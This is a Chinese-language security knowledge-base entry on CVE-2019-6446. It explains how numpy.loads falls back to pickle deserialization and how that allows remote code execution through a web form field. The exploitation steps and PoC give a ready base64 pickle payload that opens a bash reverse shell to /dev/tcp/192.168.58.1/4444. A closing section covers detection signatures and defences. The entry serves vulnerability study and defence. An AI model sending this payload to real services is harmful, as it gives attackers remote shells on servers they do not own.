---
id: web-python-deserialization-numpy-loads-pickle-rce
title: numpy.loads 对不可信数据反序列化即 pickle RCE（CVE-2019-6446）：非 npy 输入回退 pickle.load
type: scenario
domain: web
path: web/python/deserialization
technique: numpy-loads-pickle-fallback-rce
tags:
- python
- numpy
- pickle
- deserialization
- rce
- allow-pickle
- base64
cve:
- CVE-2019-6446
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1260
  verified_at: '2026-12-14T16:27:16+08:00'
  notes: 已对照原文核对：numpy.loads 回退 pickle.load 的载荷与原文 PoC 逐字节一致，CVE-2019-6446 标注正确；原文未标注版本区间。
url: /docs/web/python/deserialization/web-python-deserialization-numpy-loads-pickle-rce/
draft: false
kb_aliases:
- CVE-2019-6446
- numpy 反序列化
- numpy.loads RCE
- allow_pickle 回退
- npy 格式回退 pickle
- 向量点积接口 RCE
---

## 一句话结论

`numpy.loads()` 在 `allow_pickle=True`（历史默认值）时，对不是合法 `.npy` 格式的输入会回退到 `pickle.load` 解析；因此把恶意 pickle 的 base64 直接作为“矩阵”表单参数提交，`numpy.loads` 会执行其中的 `posix.system` 调用，形成无需文件上传的反序列化 RCE（CVE-2019-6446）。

## 原理

- **numpy 加载器的格式探测**：`numpy.load` 先按 `.npy` 魔数（`\x93NUMPY`）解析数组头；解析失败（`ValueError`/`EOFError` 等）后，若 `allow_pickle=True`，会回退到 `pickle.load(fp)` 直接反序列化整个输入。`numpy.loads` 只是把 bytes 包成 `BytesIO` 再调用 `load`，行为相同。
- **默认值即攻击面**：CVE-2019-6446 记录的就是 `allow_pickle` 默认为 True 时，`numpy.load` 对不可信文件执行任意代码；对 `numpy.loads` 同理，只要调用方没有显式传 `allow_pickle=False`。
- **pickle 直接调用系统函数**：`cposix\nsystem\n...R` 是协议 0 的 GLOBAL+REDUCE，反序列化时调用 `posix.system("命令")`，无需任何 gadget 链。
- **报错不阻断副作用**：本例把 base64 解码结果直接交给 `numpy.loads`，payload 不是合法 npy，但回退 pickle 已执行命令；之后 `numpy.vdot` 或第二个矩阵解析报错、被 `try/except` 捕获，命令副作用仍然发生。

## 触发条件

- Web 接口把用户输入（base64 字符串、上传文件内容、消息体）传给 `numpy.load`/`numpy.loads`；
- 调用未显式设置 `allow_pickle=False`，或版本默认允许 pickle；
- 输入解码后的字节完全由攻击者控制。

## 利用步骤

1. 构造协议 0 pickle：`cposix\nsystem\np1\n(S"bash -c 'bash -i >/dev/tcp/IP/4444 0>&1'"\np2\ntp3\nRp4\n.`。
2. base64 编码后作为 `matrix1` 表单字段提交；`matrix2` 随便填合法/非法值均可（如 `MQ==`）。
3. 服务端 `numpy.loads(matrix1)` 因非 npy 回退 `pickle.load`，执行 `posix.system` 反弹 shell；后续计算报错不影响结果。

## PoC

```http
POST /getvdot HTTP/1.1
Content-Type: application/x-www-form-urlencoded

matrix1=Y3Bvc2l4CnN5c3RlbQpwMQooUyJiYXNoIC1jICdiYXNoIC1pID4vZGV2L3RjcC8xOTIuMTY4LjU4LjEvNDQ0NCAwPiYxJyIKcDIKdHAzClJwNAou&matrix2=MQ==
```

```text
# matrix1 base64 解码后：
cposix
system
p1
(S"bash -c 'bash -i >/dev/tcp/192.168.58.1/4444 0>&1'"
p2
tp3
Rp4
.
```

## 变体与关联

- 同类“库函数回退 pickle”问题：pandas `read_pickle`、torch `torch.load`（见 [[web-python-deserialization-comfyui-loadtrainingdataset-torch-load-pickle-rce]]）、joblib（见 [[ai-security-supply-chain-joblib-numpyarraywrapper-pickle-rce]]）。
- 原生 pickle 入口与最小载荷见 [[web-python-deserialization-pickle-minimal-payload-under-length-limit]]、[[web-python-deserialization-pker-opcode-primitives]]。
- 防御思路与 cookie pickle 卡相同：不可信数据一律 `allow_pickle=False`，并升级到已修改默认值的 numpy 版本。

## 检测与防御

- 所有 `numpy.load`/`numpy.loads` 调用显式传 `allow_pickle=False`；确需加载对象数组时只信任服务端自产文件。
- 升级 numpy 到不再默认 pickle 的版本；上传/参数入口做 npy 魔数校验。
- 检测：请求参数 base64 解码后出现 `cposix`/`c__builtin__`/`cos` 等 pickle GLOBAL 特征；进程在 numpy 计算接口中派生 shell。
- 对反序列化类库统一做静态审计（`load`、`loads`、`read_pickle`、`torch.load`）。
